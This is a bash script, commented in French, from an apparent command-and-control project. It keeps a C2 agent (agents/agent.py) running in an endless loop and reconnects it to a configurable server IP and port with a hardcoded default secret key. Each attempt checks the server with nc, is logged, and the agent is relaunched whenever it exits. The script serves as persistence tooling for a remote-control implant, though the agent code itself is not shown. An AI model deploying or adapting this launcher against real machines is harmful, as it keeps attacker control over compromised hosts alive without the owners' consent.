#!/bin/bash
# scripts/start_agent.sh - Lance l'agent en arrière-plan avec reconnexion auto

cd ~/c2_project

# Configuration
SERVER_IP="${1:-127.0.0.1}"
SERVER_PORT="${2:-4443}"
SECRET_KEY="${3:-MySuperSecretKeyForC2Server123!}"
RETRY_DELAY="${4:-5}"
LOG_DIR="logs"

# Créer dossier logs
mkdir -p "$LOG_DIR"

echo "========================================="
echo "🤖 C2 Agent Manager - Version Auto-Reconnect"
echo "========================================="
echo "📁 Fichier agent: agents/agent.py"
echo "🌐 Serveur: $SERVER_IP:$SERVER_PORT"
echo "🔑 Clé: $SECRET_KEY"
echo "⏱️  Délai reconnexion: $RETRY_DELAY secondes"
echo "📝 Logs: $LOG_DIR/agent_$(date +%Y%m%d).log"
echo "========================================="

COUNTER=0

while true; do
    COUNTER=$((COUNTER + 1))
    TIMESTAMP=$(date '+%Y-%m-%d %H:%M:%S')
    
    echo "[$TIMESTAMP] 🔄 Tentative #$COUNTER - Lancement de l'agent..."
    echo "[$TIMESTAMP] Tentative #$COUNTER" >> "$LOG_DIR/agent_$(date +%Y%m%d).log"
    
    # Vérifier si le serveur est accessible
    if nc -z -w 2 $SERVER_IP $SERVER_PORT 2>/dev/null; then
        echo "[$TIMESTAMP] ✅ Serveur accessible"
    else
        echo "[$TIMESTAMP] ⚠️  Serveur non accessible, tentative quand même..."
    fi
    
    # Lancer l'agent avec les paramètres d'origine
    python3 agents/agent.py "$SERVER_IP" "$SERVER_PORT" "$SECRET_KEY" 2>&1 | tee -a "$LOG_DIR/agent_$(date +%Y%m%d).log"
    
    EXIT_CODE=$?
    echo "[$TIMESTAMP] 🛑 Agent arrêté (code: $EXIT_CODE)"
    echo "[$TIMESTAMP] Agent arrêté (code: $EXIT_CODE)" >> "$LOG_DIR/agent_$(date +%Y%m%d).log"
    
    if [ $EXIT_CODE -eq 0 ]; then
        echo "[$TIMESTAMP] ✅ Agent terminé normalement, redémarrage dans $RETRY_DELAY secondes..."
    else
        echo "[$TIMESTAMP] ❌ Agent planté (code: $EXIT_CODE), redémarrage dans $RETRY_DELAY secondes..."
    fi
    
    sleep $RETRY_DELAY
done
